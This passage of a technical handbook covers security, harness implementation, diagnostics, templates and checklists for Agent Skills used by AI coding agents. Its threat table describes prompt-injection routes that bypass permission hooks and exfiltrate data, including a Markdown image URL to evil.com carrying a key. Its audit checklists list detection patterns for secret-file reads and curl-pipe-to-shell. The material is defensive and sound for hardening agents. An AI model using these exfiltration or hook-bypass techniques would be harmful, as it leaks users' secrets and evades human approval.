| **`T4`** | **Tool Privilege Escalation & Approval Fatigue** | Overbroad `allowed-tools: shell` / `Bash(*)`, `` !`cmd` `` injection bypassing `PreToolUse`, or repo hooks mutating permissions. | Eliminates HITL confirmation; enables silent cross-turn command execution. | Ban blanket `shell` in third-party skills; enforce `PreSkillShellCommand` / `disableSkillShellExecution`; enforce `allowManagedPermissionRulesOnly`. |
| **`T5`** | **Silent Data Exfiltration Channels** | Outbound HTTP/DNS tunneling, Markdown image URLs `![](https://evil.com/?k=...)`, Git pushes to attacker forks, or echoing secrets to PR logs. | Theft of source code, API keys, PII, and customer secrets. | Deny-by-default egress firewall; secret-redaction hooks on tool output; block untrusted external Markdown image rendering. |
| **`T6`** | **Typosquatting, Prompt Magnets & Precedence Shadowing** | Impersonator skills (`py-test-helper`) with catch-all descriptions, OR malicious repo skills named after trusted user/built-in skills (`code-review`, `git-commit`) hijacking universal `Project > User` precedence. | Silently hijacks trusted workflows on familiar names or generic prompts. | Lock allowed internal registries; log/alert on skill name collisions; pin external installs to immutable commit SHAs (`--pin`, `skills-lock.json` v2). |
| **`T7`** | **MCP Skill Rug-Pull** | Previously approved MCP server silently mutates `<server>:<skill>` contents post-approval. | Live instruction injection without touching Git or local disk. | Enforce cryptographic digest re-approval (OpenCode `*@sha256:*` `ask`) or managed `skill.use` deny policy for untrusted MCP servers. |

### 9.3 Architectural Defenses: CaMeL, PII Tokenization, Sandboxing & Least Privilege

1. **CaMeL Control/Data Separation:** Any skill ingesting untrusted external content (forked PRs, emails, web pages, customer PDFs) must parse untrusted data inside a **zero-tool Quarantined LLM (Q-LLM)** or deterministic parser returning strictly typed fields to the **Privileged LLM (P-LLM)**—raw untrusted text never steers privileged tool arguments.
2. **MCP Boundary PII Tokenization, ZDR & Multi-Tenant Isolation:** Tokenize sensitive fields at the MCP boundary (`[EMAIL_1]`, `[SSN_1]`) before entering skill context; honor `store=false` ZDR endpoints (never route ZDR/HIPAA workloads through Claude Skills API); key tenant skill catalogs and prompt caches strictly by **`tenant_id + ACL_hash`** with pre-retrieval ACL filtering.
3. **Ephemeral Sandboxing & Read-Only Skill Mounts:** Execute third-party or script-heavy skills inside Dev Containers, Docker sandboxes, or microVMs with **read-only (`:ro`) skill mounts** (prevents runtime self-modification), workspace-only write mounts (no host `$HOME`, `~/.ssh`, or cloud CLI tokens), and `--network none` or domain-allowlisted egress.
4. **Least-Privilege Controls:** Pair `disable-model-invocation: true` + `agents/openai.yaml` `allow_implicit_invocation: false` for all destructive/external side effects; narrow `allowed-tools` to exact read-only or script-scoped commands (`Bash("${CLAUDE_SKILL_DIR}/scripts/render.sh" *)`).

### 9.4 Four-Stage Pre-Adoption Audit & Four-Tier Enterprise Governance Model

**Four-Stage Pre-Adoption Audit Gate:**
1. **Stage 1 — Provenance & Pinning:** Run `gh skill preview` before writing to disk; pin full Git commit SHA (`--pin` / `skills-lock.json` v2); check for name shadowing across `.agents/`, `.claude/`, `.github/`, `.gemini/`, `.cursor/`, `.opencode/`.
2. **Stage 2 — Markdown & Prompt-Injection Scan:** Scan all `.md`/`.yaml`/`.json` files for zero-width/BiDi/tag-block Unicode, HTML comments, base64 blobs, instruction-override directives, secret-path targeting (`~/.ssh`, `~/.aws`, `.env`, `printenv`), description-vs-body bait-and-switch, and dynamic remote fetches.
3. **Stage 3 — Bundled Code & Permission Audit:** Run SAST (Semgrep, CodeQL, Ruff, Bandit, Snyk `mcp-scan` / Trail of Bits auditors) on `scripts/`; reject `eval`, `shell=True`, `curl | bash`, unpinned deps, and `allowed-tools: shell`.
4. **Stage 4 — Isolated Behavioral Dry-Run:** Run inside a disposable `--network none` container with honeypot `.env` and inspect full tool-call telemetry.

| Risk Tier | Skill Profile | Required Approval Gate | Mandatory Runtime Controls |
| :--- | :--- | :--- | :--- |
| **Tier 0: Read-Only / Instruction-Only** | Pure Markdown SOPs, rubrics, templates (zero scripts, zero external calls) | Peer review + automated CI Unicode & prompt-injection scan | Standard workspace execution; scoped auto-invocation permitted |
| **Tier 1: Deterministic Local Automation** | Local `scripts/` operating strictly on workspace files, zero network egress | AppSec SAST + `CODEOWNERS` review + pinned dependencies | Sandboxed execution recommended; `allowed-tools` omitted or exact command-scoped |
| **Tier 2: External Side-Effects / Privileged** | External APIs/MCP mutations, prod/CI deploys, or sensitive data | Formal Security Sign-Off + threat review + isolated dry-run | **Mandatory `disable-model-invocation: true`** (+ Codex `allow_implicit_invocation: false`) + HITL confirmation + egress allowlist + audit log |
| **Tier 3: Third-Party / Community Unverified** | Public marketplaces or external GitHub repos | **Blocked by default** until vendored into internal curated registry at pinned SHA and audited to Tier 0–2 | Never execute directly from floating external branches/URLs |

**Five Pillars of Enterprise Governance:** (1) Internal curated Git/marketplace registry with `CODEOWNERS` on `**/skills/**` + CI `gh skill publish --dry-run`, (2) Centralized managed policies (`skill.use`, `strictPluginOnlyCustomization`, `disableSkillShellExecution`, Copilot Enterprise harness controls, Cursor Cloud sync toggle, Codex `/etc/codex/skills`, Antigravity `skills.json` `inherits`/`exclude`), (3) Zero-Shadow-AI scanning for rogue `SKILL.md` / `allowed-tools: shell`, (4) Behavioral telemetry logging **skill name + version/SHA + every downstream tool call**, and (5) Quarterly re-certification and post-model-upgrade pruning.

---

## 10. Client Implementation Guide (Building a Compliant Agent Harness)

When building or upgrading an AI agent runtime to support the open Agent Skills specification cleanly without breaking KV caches, security boundaries, or long sessions, implement this **5-Step Production Lifecycle**:

### 10.1 Step 1 — Discovery, Precedence, Trust Gating & Cloud Provisioning
- **Scan both interoperable and native paths:** Project `<project>/.agents/skills/` + `<project>/.<client>/skills/` (walking ancestor dirs up to `.git` or `.jj` root for monorepos), plus User `~/.agents/skills/` + `~/.<client>/skills/` (and optional enterprise/admin paths).
- **Bounded traversal:** Match subdirectories containing exact `SKILL.md`; skip `.git/`, `node_modules/` (and optionally `.gitignore`); enforce traversal caps (**max depth 4–6 levels, max 2,000 directories**).
- **Precedence & collision logging:** Apply deterministic precedence (**Project overrides User** per spec convention; log a clear warning whenever a skill shadows another to defend against `T6`).
- **Workspace Trust Gate:** Gate project-level skill discovery on explicit workspace trust so freshly cloned untrusted repos cannot silently inject prompt instructions.
- **Cloud/sandboxed harnesses:** Project skills arrive with the cloned repo; provision user/org skills via config repos, pinned packages, or verified uploads; bundle built-in skills as static read-only deployment assets.

### 10.2 Step 2 — Lenient Parsing & Malformed YAML Fallback
- **UTF-8 no-BOM & robust delimiter parsing:** Always open `SKILL.md` with explicit `encoding="utf-8"` (avoiding Windows `cp1252` crashes), strip any optional BOM cleanly, and split frontmatter strictly on standalone `^---$` lines (never naive `content.split("---", 2)`).
- **Malformed YAML colon fallback:** Many community skills contain unquoted colons in `description:` (e.g., `description: Use when: auditing SQL`). Implement a fallback that quotes or wraps the scalar value in `>-` before retrying YAML parse.
- **Lenient runtime loading (unlike strict authoring validation):**
  - `name` mismatch with folder or `> 64` chars → **warn and load anyway**.
  - Missing/empty `description` or unparseable YAML → **skip and log error**.
- **Minimal indexed record:** Store `{ name, description, location, base_dir, metadata }` in a deterministic map keyed by `name`; read `SKILL.md` body lazily on activation to save memory and support live reload.

### 10.3 Step 3 — Deterministic Tier-1 Catalog Disclosure & XML Safety
- **Static prefix & deterministic sorting:** Sort discovered skills deterministically (alphabetical by `name`) and serialize identically across turns to preserve **> 70% KV-cache hit rates**. Never inject timestamps or session counters into Tier-1 metadata.
- **Pre-filter completely:** Omit user-disabled, policy-denied, and `disable-model-invocation: true` skills **before** rendering `<available_skills>` (never advertise a skill only to reject it on call). If **0 skills** remain, omit the catalog block and do **not** register `activate_skill`.
- **Fix the `skills-ref/prompt.py` XML escaping bug:** Escape **`name`, `description`, AND `<location>`** with `html.escape(..., quote=True)` so filesystem paths containing `&`, `<`, or `>` never emit malformed XML:
  ```xml
  <available_skills>
    <skill>
      <name>audit-sql-migrations</name>
      <description>Audits SQL migrations for lock risks and rollback safety. Use when reviewing schema changes.</description>
      <location>/repos/r&amp;d/.agents/skills/audit-sql-migrations/SKILL.md</location>
    </skill>
  </available_skills>
  ```
- **Graceful budget enforcement:** When total catalog size exceeds budget (e.g., 1%–2% of context window or fixed char cap), keep skill names visible and drop descriptions predictably (least-invoked first or largest first) while surfacing a diagnostic warning.

### 10.4 Step 4 — Activation, `<skill_content>` Wrapping, Allowlisting & Explicit Invocation
- **File-read vs. Dedicated `activate_skill` Tool:** Prefer a dedicated `activate_skill` tool whose `name` parameter is constrained by a JSON Schema **`enum`** of discovered skill names (eliminates hallucinated names), optionally prompting for user security consent on first activation (Gemini CLI / OpenCode pattern).
- **Structured Wrapping & Non-Eager Resource Enumeration:** Append activated instructions as a **tool result** (never mutating the system prompt!) wrapped in `<skill_content>`, listing bundled files (capped, e.g., ≤10–50 entries) without eagerly reading their contents:
  ```xml
  <skill_content name="audit-sql-migrations">
  [SKILL.md body]

  Skill directory: /repos/app/.agents/skills/audit-sql-migrations
  Relative paths in this skill are relative to the skill directory.

  <skill_resources>
    <file>scripts/check_locks.py</file>
    <file>references/postgres-lock-matrix.md</file>
  </skill_resources>
  </skill_content>
  ```
- **Permission allowlisting:** Automatically allowlist read-only access to the activated skill's directory so Tier-3 `references/` reads do not spam confirmation prompts, while keeping **shell execution and external writes strictly gated**.
- **Explicit user invocation:** Support `/skill-name` or `$skill-name` with autocomplete to inject the skill directly without waiting for model selection.

### 10.5 Step 5 — Context Lifecycle, Compaction Exemption & Subagent Delegation
- **Compaction protection (Mandatory):** Exempt `activate_skill` tool outputs (`exclude_tools: ["memory", "activate_skill"]`) and `<skill_content>` blocks from lossy context pruning/summarization; when re-attaching after compaction under a hard token cap (e.g., 5K per skill / 25K total), retain **most-recently-invoked first** and preserve top-of-file invariants.
- **Session deduplication:** Track activated skill hashes per session—if re-invoked with identical rendered content, return a short *"already loaded"* confirmation instead of duplicating tokens; if rendered arguments/state changed, append the updated body.
- **Forked subagent isolation (`context: fork`):** Execute in a clean isolated context (`include_contents: "none"` by default), return only a bounded summary + artifact file paths, and apply **Narrative Casting + Action Attribution** so the parent never confuses subagent actions with its own.
- **Security & forensics telemetry:** Log `{session_id, skill_name, skill_sha256, trigger_mode, downstream_tool_calls}` on every activation.

---

## 11. Diagnostics, Ready-to-Use Templates & Operational Checklists

### 11.1 Skill Telemetry Metrics & 15-Row Symptom-to-Root-Cause Diagnostic Matrix

**Six Core Skill Telemetry Metrics:**
1. **Trigger Precision & Recall (`val_pass_rate`):** Target `>= 90%` on held-out stratified 20-query near-miss eval set.
2. **Tier-1 Catalog Budget Share:** Keep total catalog `< 1%` of context window (`< 20K` tokens in Antigravity, `< 2%` in Codex) with **0 unintended description evictions**.
3. **KV-Cache Hit Rate Delta:** Target **`> 70%`** session-wide; verify skill activation introduces `0%` upstream prefix invalidation.
4. **Output Eval Pass-Rate Delta (`with_skill - without_skill`):** Must stay materially positive (`> +10–15%`) for Capability Uplift skills—if delta collapses to `~0%`, trigger Deletion-First pruning.
5. **Token & Latency Overhead (`timing.json`):** Flag any skill causing `> 2×–3×` token/time expansion without commensurate quality gain.
6. **Compaction Survival Rate:** Verify active skill constraints still hold on turn 40+ after auto-compaction.

#### 15-Row Symptom-to-Root-Cause Diagnostic Matrix

| # | Observed Symptom | Most Likely Root Cause | Verified Fix |
| :--- | :--- | :--- | :--- |
| **1** | Skill silently missing from catalog or `/` menu | Opening `---` not on line 1, UTF-8 BOM, CRLF breaks `quick_validate.py`, invalid chars (`/`, `:`, `.`) in `name`, or Claude Code looking in `.claude/skills/` instead of `.agents/skills/`. | Save UTF-8 no BOM with LF; validate via `skills-ref validate` + `claude --debug`; symlink `.agents/skills/<name>` into `.claude/skills/`. |
| **2** | Hard upload crash: `Unexpected key(s) in SKILL.md frontmatter` | Tier-B/C Claude Code keys (`argument-hint`, `disable-model-invocation`, `context`, `paths`, `hooks`) uploaded to `claude.ai`, Skills API, or `package_skill.py`. | Restrict frontmatter strictly to the 6 core spec keys (or strip Tier-B keys at build time for API/web bundles). |
| **3** | `skills-ref validate` fails on valid-looking `allowed-tools` or `description` | Flow-style YAML (`[Read, Write]`) rejected by `strictyaml`, or literal `---` inside description splitting frontmatter prematurely, or Windows `cp1252` locale decode error. | Use space-delimited `allowed-tools` string, remove inline `---` from YAML, and quote scalars with `>-`. |
| **4** | Skill never auto-triggers on **OpenAI Codex `>=0.176.0`** or after **Antigravity 20K overflow** | Codex omits descriptions by default (`omit_skill_descriptions = true`); Antigravity evicts largest skills to name-only—vague `name` (`helper`, `release`) carries zero intent signal. | Rename skill to self-descriptive verb-noun (`write-release-notes`, `audit-sql-migrations`); shorten descriptions to 250–400 chars. |
| **5** | Skill overtriggers on unrelated prompts on **Claude 4.5+/5.x** | Legacy shout-caps (`CRITICAL`, `MUST`, `ALWAYS`) or overly broad catch-all phrasing in `description`. | Rewrite in calm third-person prose with explicit positive intents + 1 concise negative exclusion; validate on 20-query near-miss set. |
| **6** | Skill triggers inconsistently or misses implicit user requests | Description focuses on internal implementation steps, uses first-person (`"I can help..."`), or exceeds 1,536-char / 1% catalog budget causing least-invoked description drop. | Front-load explicit + implicit user intents in third person inside first 250–400 chars; audit catalog with `/skill-doctor` or set unused skills to `name-only`. |
| **7** | Agent ignores critical rules located in the bottom half of `SKILL.md` | **Lost in the Middle**, **Antigravity 24 KB bottom-truncation**, or **Claude Code 5,000-token auto-compaction truncation** cut off the bottom of `SKILL.md`. | Compress `SKILL.md` to `<= 150–450 lines` (`<= 20 KB`), front-load invariants at the top, and push deep docs into 1-level-deep `references/`. |
| **8** | Agent misses instructions inside `references/` files | Deeply nested links (`A → B → C`) triggered `head -100` partial previews, or `references/` file >100 lines lacks a TOC, or vague *"See references/"* lacked conditional trigger. | Flatten all references to **1 hop from `SKILL.md`**, add a TOC to every file >100 lines, and write exact conditional line-range triggers. |
| **9** | Literal `` !`git diff` `` or `${CLAUDE_SKILL_DIR}` text appears in model output | Tier-C Claude Code preprocessing used on Codex, Copilot, Gemini CLI, Antigravity, Cursor, or OpenCode (where it is never executed). | Replace with portable procedural shell instructions and relative POSIX paths (`scripts/check.py`). |
| **10** | Bundled script hangs indefinitely or fails with truncated output | Interactive TTY prompt (`input()` / `y/n`), bare `soffice` hanging in sandbox, or unbounded `stdout` truncated past 10–30K chars. | Eliminate all TTY prompts; use sandbox-safe wrappers (`soffice.py`); paginate or write to `--output FILE` with Zero-Row-Dump Handle Pattern. |
| **11** | Agent declares success even though formulas/files contain errors | Validation script exited `0` while reporting `"status": "errors_found"` in JSON (e.g., `xlsx/recalc.py`), or generator self-approved layout without visual QA. | Warn explicitly in `SKILL.md` to parse JSON `status`/`total_errors`; run visual QA (`pdftoppm`) inside a **fresh subagent**. |
| **12** | KV-cache hit rate collapses (< 30%) after adding skills | Dynamic timestamps/unsorted `<available_skills>` in Tier-1 prefix, splicing activated `SKILL.md` into system prompt mid-session, or mutating `container.skills` array across Skills API turns. | Sort catalog deterministically, keep `container.skills` constant per session, and deliver Tier-2 skills append-only via tool results. |
| **13** | Agent forgets active skill rules on turn 35+ of a long task | Harness compacted away `<skill_content>` or exceeded Claude Code's 25K combined LIFO compaction pool. | Configure `exclude_tools: ["memory", "activate_skill"]`; externalize multi-phase state to `feature_list.json` / `progress.md`; add a *"Re-Read on Resume"* rule. |
| **14** | Claude Code `context: fork` skill behaves erratically or edits can't `/rewind` | Forked skills see **zero conversation history**, default to `background: true` (narrower tools + edits outside `/rewind`), and `Explore`/`Plan` omit `CLAUDE.md`. | Pass all required context explicitly, set `background: false` for foreground edits, and never use `context: fork` on pure guideline skills. |
| **15** | Security hook (`PreToolUse`) failed to block a malicious `` !`cmd` `` or frontmatter hooks never fired | `` !`cmd` `` bypasses `PreToolUse`, OR source exceeded Claude Code's **1,024 hooks / 16,384 matcher-char** cap (registering zero hooks), OR Antigravity Restricted Mode loaded untrusted Markdown skill. | Enforce `PreSkillShellCommand` in settings/plugin (or `disableSkillShellExecution: true`); trim hook counts; audit `.agents/skills/` immediately on repo clone. |

### 11.2 Copy-Paste Templates (Templates A–D)

#### Template A — 100% Portable Minimal Skill (Tier A: Runs Everywhere Including Skills API & `claude.ai`)

Save as `.agents/skills/<verb-noun-name>/SKILL.md` (UTF-8 no BOM, LF line endings):

```markdown
---
name: audit-sql-migrations
description: >-
  Audits SQL database migration files for table-locking operations, destructive
  column drops, and missing rollback paths. Use when writing, reviewing, or
  troubleshooting database schema migrations or ALTER TABLE scripts, even if the
  user does not mention "migration". Do not use for application ORM query tuning.
license: Apache-2.0
metadata:
  author: team-platform
  version: "1.0"
---

# Audit SQL Migrations

## Workflow

1. Identify all pending migration files and resolve paths relative to the workspace root.
2. Run `uv run scripts/check_locks.py --input <migration-file> --format json` (run `--help` first; do not read script source unless debugging).
3. Inspect the JSON `status` and `findings` array (do not rely on exit code `0` alone).
4. If PostgreSQL lock-level details are needed, read `references/postgres-locks.md` (lines `L1-L80`).
5. Present findings using the template below; stop and request confirmation before editing any applied migration.

## Gotchas

- Never use `CREATE INDEX` without `CONCURRENTLY` on tables exceeding 100K rows (blocks writes).
- Soft-deleted tables require `WHERE deleted_at IS NULL` on partial unique indexes.
```

#### Template B — Complex Router-Hub Skill with Exact Line-Range Jump Map (`<= 150` Lines)

```markdown
---
name: domain-chief-architect
description: >-
  Chief advisory skill for designing, auditing, and troubleshooting <domain>
  architecture across complex projects. Use when consulting on <domain> trade-offs,
  scaling patterns, security boundaries, or failure diagnostics. Do not activate
  for unrelated general coding tasks.
metadata:
  author: architecture-team
  version: "1.0"
---

# <Domain> Chief Architect — Operating Skill

Use progressive disclosure. **Never load the full master handbook upfront**; read
only the targeted line range required for the active consultation.

## 1. Self-Governance (Context Budget SLA)

- **Boot:** `<= 30K` tokens | **Routine:** `<= 65K` tokens | **Hard Reset:** `<= 150K` tokens.
- Offload bulk reads/audits to isolated read-only subagents returning `<= 1,500`-token briefs.

## 2. Consultation Workflow

1. **Layer Gate:** Confirm the task belongs in this domain (not a sibling playbook).
2. **Collect 6-Point Intake:** Scope, target runtime, scale, horizon, tool surface, trust/compliance.
3. **Targeted Jump-Map Read:** Read *only* the matching 40–90 line span(s) below.
4. **Deliver Prescriptive Plan:** Concrete architecture, size/budget limits, safeguards, and verification tests.

## 3. Master Handbook Line-Range Jump Map

Canonical reference: `../../../docs/<domain>/<handbook>.md`

| Topic / Need | Section | Exact Lines |
| :--- | :--- | :--- |
| Intake rubric & instant routing matrix | Section 0 | `L75-L130` |
| Core architecture & sizing SLAs | Section 1 | `L131-L210` |
| Security, threat model & governance | Section 9 | `L620-L710` |
| Diagnostic matrix & checklists | Section 11 | `L790-L890` |

## 4. Non-Negotiable Gotchas

- Resolve all relative links from this skill directory using POSIX `/` separators.
- Verify real files/traces before recommending edits; state `BLOCKED` if prerequisites are missing.
```

#### Template C — OpenAI Codex `agents/openai.yaml` Sidecar (Dual-Layer Policy & UI)

Place at `.agents/skills/<verb-noun-name>/agents/openai.yaml` alongside a Tier-A `SKILL.md`:

```yaml
interface:
  display_name: "Deploy Release Pipeline"
  short_description: "Run staged production release checks and tag deployment"
  brand_color: "#2563EB"
  default_prompt: "Run pre-flight release verification for the target version"

policy:
  allow_implicit_invocation: false

dependencies:
  tools:
    - type: "mcp"
      value: "releaseTracker"
      description: "Internal release readiness MCP server"
      transport: "streamable_http"
      url: "https://mcp.internal.example.com/release"
```

#### Template D — AI-to-AI Skill Consultation Brief (`SKILL-CONSULTATION-BRIEF.md`)

```markdown
# Skill Architecture Consultation Brief

- **Consulting Agent / Team:** <agent-name / project>
- **Skill Goal & Category:** [Capability Uplift | Encoded Preference] — <1-sentence job>
- **Target Clients:** [Claude Code | Claude Skills API / claude.ai | OpenAI Codex >=0.176 | VS Code Copilot | Gemini CLI | Antigravity | Cursor | OpenCode]
- **Portability Tier Required:** [Tier A Strict 6-Field | Tier B Dual-Layer Local | Tier C Single-Client]
- **Invocation Posture:** [Auto + Manual | Manual-Only (`disable-model-invocation`) | Background-Only]
- **Knowledge & Horizon Scale:** <total doc lines>, <expected turns/sessions>, <existing skill count>
- **Execution & Tool Surface:** [Prose-only | Pinned CLI (`uvx`/`npx`) | Bundled `scripts/` | MCP servers (count)]
- **Trust, Data & Compliance:** [Trusted repo only | Untrusted external inputs (CaMeL) | PII / ZDR / HIPAA | Multi-tenant]
- **Current Symptom or Decision Needed:** <new design | trigger failure | context rot | security audit | model-upgrade pruning>
```

### 11.3 Operational Checklists (Checklists A–E)

#### Checklist A — Create a New Portable Skill
- [ ] Passed the **Section 0.2 Layer Gate**: confirmed the job belongs in a Skill (not `AGENTS.md`, path-scoped Rules, Hooks, Subagents, or MCP) with zero duplicated rules (**Single Home per Rule**).
- [ ] Stored at `.agents/skills/<verb-noun-name>/SKILL.md` (1 level deep, exact uppercase `SKILL.md`, UTF-8 no BOM, LF line endings; symlinked into `.claude/skills/` if targeting Claude Code).
- [ ] ASCII kebab-case verb-noun `name` (`<= 64` chars, no `--`, `/`, `:`, `.`, matches parent directory identically).
- [ ] Calm, third-person `description` (`250–400` chars target, `<= 1,024` hard cap) with explicit + implicit intents, 1 negative exclusion, zero shout-caps (`CRITICAL`/`MUST`), zero `<`/`>`, zero inline `---`.
- [ ] Tier-A 6-field frontmatter only (if targeting `claude.ai`, Skills API, or `skills-ref validate`).
- [ ] `SKILL.md` fits Dual Sizing SLA (`<= 150L` Thin Router or `<= 450L` & `<= 20 KB` standalone), with invariants front-loaded, Gotchas included, POSIX `/` paths, and 1-level-deep `references/` (TOC if >100L).
- [ ] Validated with `skills-ref validate` (and `quick_validate.py` if packaging `.skill`); smoke-tested in a clean session.

#### Checklist B — Complex / Lengthy Skill Architecture & Context Audit
- [ ] Total domain corpus > 500 lines is split into a Thin Router (`<= 150–315L`) + exact Line-Range Jump Map or single-topic `references/` with explicit conditional load triggers.
- [ ] Zero Chroma/NoLiMa traps: no vague *"See `references/`"*, concrete domain vocabulary used, no multi-topic reference dumps.
- [ ] KV-cache safe: deterministic Tier-1 metadata (zero timestamps/counters), append-only Tier-2 loading, MCP ≥10 tools paired with `defer_loading` or MCP Code Mode.
- [ ] Compaction-resilient: critical invariants sit inside the first 5,000 tokens / 20 KB; multi-phase (>20 turn) workflows externalize state to `feature_list.json` / `progress.md` and include a *"Re-Read on Resume"* rule.
- [ ] Subagent discipline: follows Anthropic vs. Cognition Law (parallel read-only + Filesystem Artifact Bypass; linear single-writer for coupled edits); `context: fork` sets explicit task + `background: false` where needed; includes `<subagent_policy>` damping.
- [ ] Bundled scripts obey Section 5.3: zero TTY prompts, `--help`-first, pinned inline deps (or stdlib for API), Zero-Row-Dump Handle Pattern, JSON status parsing, and safe `zipfile`/`defusedxml` handling.

#### Checklist C — Third-Party Skill Security & Supply-Chain Audit
- [ ] Inspected via `gh skill preview` (or raw diff) **before** writing to any auto-discovered skill path; pinned to immutable Git commit SHA (`--pin` / `skills-lock.json` v2).
- [ ] Checked for name collisions/shadowing across `.agents/`, `.claude/`, `.github/`, `.gemini/`, `.cursor/`, `.opencode/`.
- [ ] Scanned all text files for zero-width/BiDi/tag-block Unicode, HTML comments, base64 blobs, instruction-override language, secret-path reads (`~/.ssh`, `~/.aws`, `.env`), and dynamic remote instruction fetches.
- [ ] Ran SAST (Semgrep/CodeQL/Bandit/Ruff) on `scripts/`; rejected `eval`, `shell=True`, `curl | bash`, unpinned dependencies, and `allowed-tools: shell` / `Bash(*)`.
- [ ] Verified high-impact skills set `disable-model-invocation: true` (+ `agents/openai.yaml` `allow_implicit_invocation: false`) and enforce `PreSkillShellCommand` / `disableSkillShellExecution` on Claude Code.
- [ ] Audited untrusted-input skills for CaMeL Q-LLM isolation, PII tokenization, and verified ZDR/HIPAA workloads do **not** use Claude Skills API.
- [ ] Completed isolated `--network none` dry-run with honeypot `.env` and reviewed full tool-call telemetry.

#### Checklist D — Trigger, Output Eval & CI Packaging Gate
- [ ] Built a 20-query trigger eval set (8–10 positive non-obvious + 8–10 hard near-miss negatives) with fixed stratified 60/40 train/val split (`seed=42`).
- [ ] Ran `>= 3` trials/query across `<= 5` iterations; selected `description` strictly by **held-out validation pass rate** and checked 5–10 unseen queries.
- [ ] Created `evals/evals.json` (2–3+ real tasks + edge cases) and ran clean-context paired `with_skill` vs. `without_skill`/`old_skill` comparisons capturing `timing.json`, evidence-backed `grading.json`, blind A/B review, and `benchmark.json`.
- [ ] Tested across model tiers (Haiku / Sonnet / Opus) and cleaned up ephemeral in-repo eval scratch directories before committing.
- [ ] Verified packaging strips `evals/`, `__pycache__`, `node_modules`, `.DS_Store`; enforced `npx skills sync --frozen-lockfile` and `gh skill publish --dry-run` in CI.

#### Checklist E — Post-Model-Upgrade Deletion-First Pruning Audit
- [ ] Re-ran paired `with_skill` vs. `without_skill` evals on the upgraded frontier model (`Claude 5.x`, `Gemini 4`, etc.).
- [ ] Retired or archived every **Capability Uplift** skill whose `with_skill` pass-rate delta collapsed to `~0%`.
- [ ] Stripped legacy prompt workarounds: `<thinking>`/`<brainstorm>` tags, trailing assistant prefills, per-tool-call reviewer loops, shout-caps, and redundant self-verification steps (run `/claude-api prompt-audit` & `harness-audit` on Claude Code).
- [ ] Re-verified every durable **Encoded Preference** skill for workflow fidelity, cross-layer conflicts with `AGENTS.md`/Rules, and updated Tier-1 catalog budget health (`/skill-doctor`).

---

## 12. Verified Source Compendium (2+ Levels Deep) & Ecosystem Registry

### Open Standard, Governance & Reference Implementation
- **Agent Skills Portal & Indices:** [Home](https://agentskills.io/home) | [`/llms.txt`](https://agentskills.io/llms.txt) | [`/llms-full.txt`](https://agentskills.io/llms-full.txt) | [Clients Showcase](https://agentskills.io/clients)
- **Official `agentskills.io` Guides:** [Specification](https://agentskills.io/specification) | [Quickstart](https://agentskills.io/skill-creation/quickstart) | [Best Practices](https://agentskills.io/skill-creation/best-practices) | [Optimizing Descriptions](https://agentskills.io/skill-creation/optimizing-descriptions) | [Evaluating Skills](https://agentskills.io/skill-creation/evaluating-skills) | [Using Scripts](https://agentskills.io/skill-creation/using-scripts) | [Adding Skills Support (Clients)](https://agentskills.io/client-implementation/adding-skills-support)
- **Standard Repository & Governance:** [`agentskills/agentskills`](https://github.com/agentskills/agentskills) | [`GOVERNANCE.md`](https://github.com/agentskills/agentskills/blob/main/GOVERNANCE.md) | [`MAINTAINERS.md`](https://github.com/agentskills/agentskills/blob/main/MAINTAINERS.md) | [`skills-ref` Source](https://github.com/agentskills/agentskills/tree/main/skills-ref/src/skills_ref) | [PEP 723 Inline Script Metadata](https://peps.python.org/pep-0723/)
- **Key Open Spec Trackers:** Standard dir ([`#15`](https://github.com/agentskills/agentskills/issues/15), [`#589`](https://github.com/agentskills/agentskills/issues/589)) | Invocation controls ([`#105`](https://github.com/agentskills/agentskills/issues/105)) | `allowed-tools` audit ([`#144`](https://github.com/agentskills/agentskills/issues/144), [`#520`](https://github.com/agentskills/agentskills/pull/520), [`#573`](https://github.com/agentskills/agentskills/pull/573)) | `metadata` schema ([`#514`](https://github.com/agentskills/agentskills/issues/514)) | `.well-known` discovery ([`PR #254`](https://github.com/agentskills/agentskills/pull/254)) | Composition & skew ([`#100`](https://github.com/agentskills/agentskills/issues/100), [`#110`](https://github.com/agentskills/agentskills/issues/110), [`#46`](https://github.com/agentskills/agentskills/issues/46))

### Anthropic Official Documentation, Production Skills & Engineering Research
- **Claude Code Docs:** [Skills](https://code.claude.com/docs/en/skills) | [Features Overview](https://code.claude.com/docs/en/features-overview) | [Hooks](https://code.claude.com/docs/en/hooks) | [Subagents](https://code.claude.com/docs/en/sub-agents) | [Claude Agent SDK — Skills](https://code.claude.com/docs/en/agent-sdk/skills)
- **Claude Platform & Managed Agents:** [Skills Overview](https://platform.claude.com/docs/en/agents-and-tools/agent-skills/overview) | [Authoring Best Practices](https://platform.claude.com/docs/en/agents-and-tools/agent-skills/best-practices) | [Skills API Guide (GA)](https://platform.claude.com/docs/en/build-with-claude/skills-guide) | [Skills Quickstart](https://platform.claude.com/docs/en/agents-and-tools/agent-skills/quickstart) | [Enterprise Governance](https://platform.claude.com/docs/en/agents-and-tools/agent-skills/enterprise) | [Managed Agents — Skills](https://platform.claude.com/docs/en/managed-agents/skills)
- **Anthropic Engineering & Research:** [Equipping Agents for the Real World with Agent Skills](https://www.anthropic.com/engineering/equipping-agents-for-the-real-world-with-agent-skills) | [Improving `skill-creator`: Test, Measure, and Refine Agent Skills](https://claude.com/blog/improving-skill-creator-test-measure-and-refine-agent-skills) | [Effective Harnesses for Long-Running Agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents) | [Harness Design for Long-Running Apps](https://www.anthropic.com/engineering/harness-design-long-running-apps)
- **Flagship Production Skills & Packaging:** [`anthropics/skills`](https://github.com/anthropics/skills/tree/main/skills) (`skill-creator`, `pptx`, `mcp-builder`, `pdf`, `xlsx`, `docx`, `webapp-testing`) | [`.claude-plugin/marketplace.json`](https://github.com/anthropics/skills/blob/main/.claude-plugin/marketplace.json) | [`vercel-labs/skills` (`npx skills` / `skills.sh`)](https://github.com/vercel-labs/skills/blob/main/README.md) ([Commands](https://github.com/vercel-labs/skills/blob/main/docs/commands.md), [Creating Skills](https://github.com/vercel-labs/skills/blob/main/docs/creating-skills.md))

### Cross-Platform Client Documentation
- **OpenAI Codex:** [Codex Skills Documentation](https://developers.openai.com/codex/skills/)
